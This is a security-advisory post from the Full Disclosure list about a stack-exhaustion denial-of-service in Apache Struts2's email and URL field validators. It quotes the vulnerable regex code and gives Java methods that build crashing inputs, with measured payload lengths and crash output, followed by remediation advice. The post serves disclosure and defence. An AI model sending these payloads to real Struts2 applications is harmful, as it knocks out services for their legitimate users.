---
title: "Full Disclosure: Apache Struts2 <=7.5.1 and <=6.13.0 -- EmailValidator/URLValidator Field Validators Uncaught StackOverflowError Denial of Service"
source: https://seclists.org/fulldisclosure/2027/Jan/8
source_host: seclists.org
clip_date: 2027-01-03T00:14:06+08:00
trace_id: 6e7998d8-2eeb-4250-a047-6613c190bd04
content_hash: 7ba3a059c9165b870146a0780d92508aceeed538587b2f19a57ff949b715b5d2
status: synced
tags: []
series: null
feed_source: Full Disclosure·漏洞披露
ai_summary: null
ai_summary_style: null
images_status:
  total: 0
  succeeded: 0
  failed_urls: []
notion_page_id: 44975244-d011-81eb-8ecc-c8248fd0bdce
ioc: null
---

## Full Disclosure mailing list archives

## Apache Struts2 <=7.5.1 and <=6.13.0 -- EmailValidator/URLValidator Field Validators Uncaught StackOverflowError Denial of Service

* * *

*From*: Daniel Owens via Fulldisclosure <fulldisclosure () seclists org>  
*Date*: Fri, 1 Jan 2027 02:06:36 +0000  

* * *

````swift
Apache Struts2 -- versions <=7.5.1 and <=6.13.0 -- ships `EmailValidator` and `URLValidator` field validators -- 
accessed through direct calls, annotations, or such tags as `<field-validator type="email"/>` and `<field-validator 
type="url"/>` -- that match an attacker-supplied form or query parameter value against regular expressions whose 
quantified groups are compiled by HotSpot's `java.util.regex` engine into a recursive `Loop`/`GroupTail` construct.  
Because this construct consumes a fresh set of Java call-stack frames per repetition regardless of whether the match 
ultimately succeeds or fails, a value of only a few kilobytes drives the recursion deep enough to exhaust the handling 
thread's stack with an uncaught `StackOverflowError` that nothing in the default interceptor stack -- not even 
`ExceptionMappingInterceptor`, whose own Javadoc states its purpose is to catch otherwise-uncaught failures -- can 
intercept, as `StackOverflowError` extends `Error` rather than `Exception`.

Impact
Any unauthenticated remote client able to submit an ordinary HTML form or query-string value to an action whose 
configuration uses the stock `email` or `url` field validator -- an extremely common, zero-config input-validation 
choice requiring neither a second vulnerability nor any special structure beyond sheer length -- can abort request 
processing on the handling thread with an uncaught `StackOverflowError` by supplying a value built from a few kilobytes 
of an otherwise ordinary-looking repeated character sequence.  Because Struts2 executes all configured validators on a 
field without short-circuiting by default (and neither validator enforces a built-in length bound), the value need not 
appear malformed; any matching repeated group drives the same recursive construct once it appears enough times.  Since 
`StackOverflowError` extends `Error` rather than `Exception`, it bypasses `ExceptionMappingInterceptor` and the default 
response handler, aborting the handling thread's execution outright.

While a surrounding Servlet container (such as Tomcat or Jetty) typically catches `Throwable` at the worker boundary -- 
preventing the Java Virtual Machine (JVM) process from exiting and recycling or replacing the affected worker thread -- 
it surfaces a raw `HTTP 500` or abruptly closes the connection.  Under concurrent requests, repeated stack unwinding, 
massive stack-trace serialization to disk logs, and worker-thread saturation enable a low-bandwidth Denial of Service 
(DoS) against legitimate traffic, while abrupt unwinding risks leaving `ThreadLocal` state or locks uncleaned on pooled 
threads.

It should be noted that developers can also supply custom regular expressions to `RegexFieldValidator`, which can 
exhibit the same stack-exhaustion behaviour if they rely on quantified groups.

Examples
`EmailValidator` sets its regular expression once, in its no-argument constructor, from a `public static final` literal 
that application developers need not (and normally would not) override; the local-part group `(\.['_a-z0-9-\+]+)*` is 
both quantified and capturing.  Because of how it is structured, `EmailValidator` inherits `validateFieldValue` from 
`RegexFieldValidator`, where `matcher.matches()` is wrapped in a try-finally block without a `catch` clause, allowing 
`StackOverflowError` instances to propagate straight up the call stack.

Conversely, `URLValidator` does not delegate to `RegexFieldValidator`, instead compiling and matching 
`DEFAULT_URL_REGEX` directly.  The path-segment group `(?:(?:/(?:[...]|%[0-9a-f]{2})*)*)` nests one quantified 
non-capturing group inside of another quantified one, and any length guard must be inserted immediately prior to the 
`getUrlPattern().matcher(stringValue).matches()` call.

Both validators ship registered under short, bare names in Struts2's built-in validator-type registry, allowing a field 
configuration to select either vulnerable regular expression with nothing more than `type="email"` or `type="url"` (or 
the matching annotation), in addition to direct programmatic invocation.

```xml
<validator name="email" class="org.apache.struts2.validator.validators.EmailValidator"/>
<validator name="url" class="org.apache.struts2.validator.validators.URLValidator"/>
```
Snippet from `core/src/main/resources/org/apache/struts2/validator/validators/default.xml`, lines 38 and 40, showing 
the validator registration

```java
public class EmailValidator extends RegexFieldValidator {

    public static final String EMAIL_ADDRESS_PATTERN = 
"\\b^['_a-z0-9-\\+]+(\\.['_a-z0-9-\\+]+)*@[a-z0-9-]+(\\.[a-z0-9-]+)*\\.([a-z]{2,6})$\\b";

    public EmailValidator() {
        setRegex(EMAIL_ADDRESS_PATTERN);
        setCaseSensitive(false);
    }

} 
```
Code snippet from `core/src/main/java/org/apache/struts2/validator/validators/EmailValidator.java`, which, 
incidentally, is identical to `com.opensymphony.xwork2.validator.validators.EmailValidator` except for unimportant 
casing and the superclass's regular-expression setter name -- superficial differences

```java
// Lines 50-69
public class URLValidator extends FieldValidatorSupport {

    private static final Logger LOG = LogManager.getLogger(URLValidator.class);

    public static final String DEFAULT_URL_REGEX = "^(?:https?|ftp)://" +
            "(?:(?:[a-z0-9$_.+!*'(),;?&=\\-]|%[0-9a-f]{2})+" +
            "(?::(?:[a-z0-9$_.+!*'(),;?&=\\-]|%[0-9a-f]{2})+)?" +
            "@)?#?" +
            "(?:(?:(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\\.)*" +
            "[a-z][a-z0-9-]*[a-z0-9]" +
            "|(?:(?:[1-9]?\\d|1\\d{2}|2[0-4]\\d|25[0-5])\\.){3}" +
            "(?:[1-9]?\\d|1\\d{2}|2[0-4]\\d|25[0-5])" +
            ")(?::\\d+)?" +
            ")(?:(?:/(?:[a-z0-9$_.+!*'(),;:@&=\\-]|%[0-9a-f]{2})*)*" +
            "(?:\\?(?:[a-z0-9$_.+!*'(),;:@&=\\-/]|%[0-9a-f]{2})*)?)?" +
            "(?:#(?:[a-z0-9$_.+!*'(),;:@&=\\-]|%[0-9a-f]{2})*)?" +
            "$";

    private String urlRegexExpression;
    private Pattern urlPattern = Pattern.compile(DEFAULT_URL_REGEX, Pattern.CASE_INSENSITIVE);

// ...
// Lines 98-113
    protected void validateValue(Object object, Object value) {
        String stringValue = Objects.toString(value, EMPTY_STRING).trim();
        if (stringValue.isEmpty()) {
            LOG.debug("Value for field {} is empty, won't ba validated, please use a required validator", fieldName);
            return;
        }

        try {
            setCurrentValue(value);
            if (!(value.getClass().equals(String.class)) || !getUrlPattern().matcher(stringValue).matches()) {
                addFieldError(fieldName, object);
            }
        } finally {
            setCurrentValue(null);
        }
    } 
```
Snippets from `core/src/main/java/org/apache/struts2/validator/validators/URLValidator.java`, showing how 
`URLValidator` operates (again, the 6.y differences are minor)

```java
    protected void validateFieldValue(Object object, String value, String regexToUse) {
        // string must not be empty
        String str = value.trim();
        if (str.isEmpty()) {
            LOG.debug("Value is empty, please use a required validator");
            return;
        }

        // match against expression
        Pattern pattern;
        if (isCaseSensitive()) {
            pattern = Pattern.compile(regexToUse);
        } else {
            pattern = Pattern.compile(regexToUse, Pattern.CASE_INSENSITIVE);
        }

        String compare = value;
        if (isTrimed()) {
            compare = compare.trim();
        }

        try {
            setCurrentValue(compare);
            Matcher matcher = pattern.matcher(compare);
            if (!matcher.matches()) {
                addFieldError(fieldName, object);
            }
        } finally {
            setCurrentValue(null);
        }
    } 
```
Code from `core/src/main/java/org/apache/struts2/validator/validators/RegexFieldValidator.java`, lines 128-156, showing 
where the `matcher.matches()` call is made and the lack of a `catch` block

Dynamic Testing
Measured directly against both versions on a Corretto 17.0.21.1 Java Runtime Environment (JRE), a dense, 
all-`/`-repetition path segment (`http://a.co` followed by `n` slashes) crashes URLValidator's matcher at `n = 2,032` 
(2,043 bytes) under the JVM's default thread stack size, while a smaller `-Xss512k` configuration crashes at `n = 742` 
(753 bytes).  A dense, `.a`-repetition local part crashes `EmailValidator`'s matcher at 1,730 repetitions (3,466 bytes) 
under the default stack and at 767 repetitions (1,540 bytes) under `-Xss512k`.  A fault-injection replay through the 
real, unmodified `EmailValidator`/`URLValidator#validate()` entry point -- the same one that `ValidationInterceptor` 
calls on every request carrying a configured field validator -- reproduces an identical, uncaught 
`java.lang.StackOverflowError` surfacing directly out of 
`java.util.regex.Pattern$Loop`/`Pattern$GroupTail`/`Pattern$Prolog`.

```java
    static String urlPayload(int reps) {
        StringBuilder sb = new StringBuilder("http://a.co";);
        for (int i = 0; i < reps; i++) sb.append('/');
        return sb.toString();
    }

    static String emailPayload(int reps) {
        StringBuilder sb = new StringBuilder("a");
        for (int i = 0; i < reps; i++) sb.append(".a");
        sb.append("@a.co");
        return sb.toString();
    }
```
Sample methods showing how to build out the payloads

```java
private int urlFieldErrors(String url) throws Exception {
    ActionSupport action = new ActionSupport() {
        public String getMyHomepage() { return url; }
    };
    URLValidator validator = new URLValidator();
    validator.setValidatorContext(new DelegatingValidatorContext(action, tpf));
    validator.setFieldName("myHomepage");
    validator.setDefaultMessage("invalid url");
    validator.setValueStack(ActionContext.getContext().getValueStack());
    validator.validate(action);
    return action.getFieldErrors().size();
}
```
Representative method from `ValidatorPatchProof.java` -- `emailFieldErrors(String)` is the same shape against 
`EmailValidator`/`getMyEmail()` -- that can be used to call the validator

```text
=== Ordinary values (regression check) ===
email 'tmjee () yahoo com' fieldErrors=0 (expect 0)
email 'not-an-email' fieldErrors=1 (expect 1, rejected by the real matcher, not the new guard)
url 'http://example.com/a/b?c=d&apos; fieldErrors=0 (expect 0)
url 'not a url' fieldErrors=1 (expect 1, rejected by the real matcher, not the new guard)

=== Malicious payloads that crash the raw, unmodified regex (per the previous section) ===
malicious URL payload length=5011
malicious email payload length=10006
Exception in thread "main" java.lang.StackOverflowError
        at java.base/java.util.regex.Pattern.lambda$union$4(Pattern.java:5639)
        at java.base/java.util.regex.Pattern.lambda$union$4(Pattern.java:5639)
        at java.base/java.util.regex.Pattern$CharProperty.match(Pattern.java:3957)
        at java.base/java.util.regex.Pattern$Branch.match(Pattern.java:4761)
        at java.base/java.util.regex.Pattern$GroupHead.match(Pattern.java:4816)
        at java.base/java.util.regex.Pattern$Loop.matchInit(Pattern.java:4950)
        at java.base/java.util.regex.Pattern$Prolog.match(Pattern.java:4871)
        at java.base/java.util.regex.Pattern$BmpCharProperty.match(Pattern.java:3982)
        at java.base/java.util.regex.Pattern$GroupHead.match(Pattern.java:4816)
        at java.base/java.util.regex.Pattern$Loop.match(Pattern.java:4925)
        at java.base/java.util.regex.Pattern$GroupTail.match(Pattern.java:4847)
        at java.base/java.util.regex.Pattern$Loop.matchInit(Pattern.java:4952)
        ... (thousands more identical Prolog/BmpCharProperty/GroupHead/Loop/GroupTail frames, repeating until the stack 
is exhausted) ...
```
Output from testing against `URLValidator` and `EmailValidator`, showing the crash

Recommendation
An attacker-controlled string must never reach a quantified-group regular expression's matcher without first being 
bounded to a length the recursive construct cannot meaningfully exceed in call-stack depth, because neither outcome of 
the match -- success or failure -- changes how many stack frames `java.util.regex` consumes getting there, and no 
interceptor in Struts2's default stack is positioned to recover from the `Error` once thrown.  While it would be ideal 
to rewrite the two regular expressions in question, doing so risks silently changing which values existing 
applications' fields accept or reject in a way a length bound does not.  Similarly, a bare `catch (Throwable)`/`catch 
(StackOverflowError)` wrapper around the match call might seem expedient, but doing so allows the attacker to burn a 
full stack's worth of compute on every request and drives the thread to its stack-exhaustion ceiling, leaving unrelated 
calls (or concurrent requests) liable, themselves, to throw uncaught, unhandled errors.

Instead, `EmailValidator` should reject any value longer than 254 bytes -- RFC 5321 §4.5.3.1.3's own ceiling for a 
complete email address -- with an ordinary field-validation error before calling the inherited 
`RegexFieldValidator#validateFieldValue`; this ceiling sits comfortably below every crash length measured, across stack 
sizes from a deliberately reduced `-Xss512k` to the JVM's default, while also being grounded directly in the RFC.  
`URLValidator#validateValue` is more nuanced, since RFC 3986 lacks a maximum URL length and the common 2,000-byte 
ceiling used by various libraries is still too large -- attackers can crash the thread with strings well under that 
limit.  Based on testing across stack sizes down to `-Xss512k` (where 753 bytes already overflows), 512 bytes is the 
safest hard ceiling when retaining `DEFAULT_URL_REGEX` unchanged (whereas applications that must accept longer URLs, 
such as OAuth callbacks or signed cloud URLs, must replace the nested quantified path group with an iterative or 
non-backtracking check).  As a defence-in-depth measure, a `catch (StackOverflowError)` block should also wrap both 
matcher call sites, logging the condition and recording an ordinary field-validation failure rather than allowing it to 
propagate as an uncaught `Error`.
_______________________________________________
Sent through the Full Disclosure mailing list
https://nmap.org/mailman/listinfo/fulldisclosure
Web Archives & RSS: https://seclists.org/fulldisclosure/
````
